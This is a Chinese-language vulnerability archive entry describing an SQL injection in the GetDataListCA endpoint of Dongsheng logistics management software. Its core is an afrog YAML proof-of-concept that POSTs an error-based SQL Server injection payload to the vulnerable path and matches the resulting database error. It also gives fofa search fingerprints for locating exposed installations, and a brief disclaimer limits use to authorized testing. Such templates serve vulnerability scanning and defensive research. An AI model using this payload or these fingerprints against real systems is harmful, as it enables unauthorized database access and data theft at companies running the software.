---
title: 'dongshengwuliu-getdatalistca-sqli: 东胜物流软件GetDataListCA接口存在SQL注⼊漏洞'
cve: ''
severity: 高危
type: ''
vendor: 东胜
product: 东胜物流管理软件
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dongshengwuliu-getdatalistca-sqli.yaml
biupoc_url: https://poc.biu.life/ti/pLxbjyOE6oVmS5U3P9vUVUBFCVRun1PamVr6mox8Qvm92az_fsdYmmgTpIa5GNylZO5ssIj1ynnRb7ju7o32XjArRC1X4C-JwGKW9ycMgAzzvSQtMTBJnhoyNj7wAb9UoygbqyMPo18TMY2KaVr1_PBbsK3yLRY7
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetDataListCA%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3423519.html
- https://www.secevery.com/toBugInfo?id=1856621757140353025
- https://ddpoc.com/DVB-2024-8456.html
- https://starmap.dbappsecurity.com.cn/info/7130
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
---

# dongshengwuliu-getdatalistca-sqli: 东胜物流软件GetDataListCA接口存在SQL注⼊漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pLxbjyOE6oVmS5U3P9vUVUBFCVRun1PamVr6mox8Qvm92az_fsdYmmgTpIa5GNylZO5ssIj1ynnRb7ju7o32XjArRC1X4C-JwGKW9ycMgAzzvSQtMTBJnhoyNj7wAb9UoygbqyMPo18TMY2KaVr1_PBbsK3yLRY7) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：东胜物流管理软件
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

东胜物流软件是青岛东胜伟业软件有限公司一款集订单管理,仓库管理,运输管理等多种功能于一体的物流管理软件。东胜物流软件GetDataListCA接口存在SQL注⼊漏洞。fofa: body="FeeCodes/CompanysAdapter.aspx" || body="dhtmlxcombo_whp.js" ||body="dongshengsoft" || body="theme/dhtmlxcombo.css"

## PoC

```yaml
id: dongshengwuliu-getdatalistca-sqli

info:
  name: 东胜物流软件GetDataListCA接口存在SQL注⼊漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    东胜物流软件是青岛东胜伟业软件有限公司一款集订单管理,仓库管理,运输管理等多种功能于一体的物流管理软件。东胜物流软件GetDataListCA接口存在SQL注⼊漏洞。
    fofa: body="FeeCodes/CompanysAdapter.aspx" || body="dhtmlxcombo_whp.js" ||body="dongshengsoft" || body="theme/dhtmlxcombo.css"
  reference:
    - https://mp.weixin.qq.com/s/SMHfx6LW2o505t4K5mzgNw
  tags: dongshengwuliu,sqli
  created: 2025/09/09

rules:
  r0:
    request:
      method: POST
      path: /MvcShipping/MsCwGenlegAccitems/GetDataListCA
      body: |
        PACCGID=-1')and 1<@@VERSION--
    expression: response.status == 500 && response.body.bcontains(b"nvarchar") && response.body.bcontains(b"Microsoft SQL Server")
expression: r0()
```

独立文件：[`pocs/2025/2025_dongshengwuliu-getdatalistca-sqli-东胜物流软件getdatalistca接口存在sql注-漏洞.yaml`](../../pocs/2025/2025_dongshengwuliu-getdatalistca-sqli-东胜物流软件getdatalistca接口存在sql注-漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dongshengwuliu-getdatalistca-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6GetDataListCA%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3423519.html
- https://www.secevery.com/toBugInfo?id=1856621757140353025
- https://ddpoc.com/DVB-2024-8456.html
- https://starmap.dbappsecurity.com.cn/info/7130
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
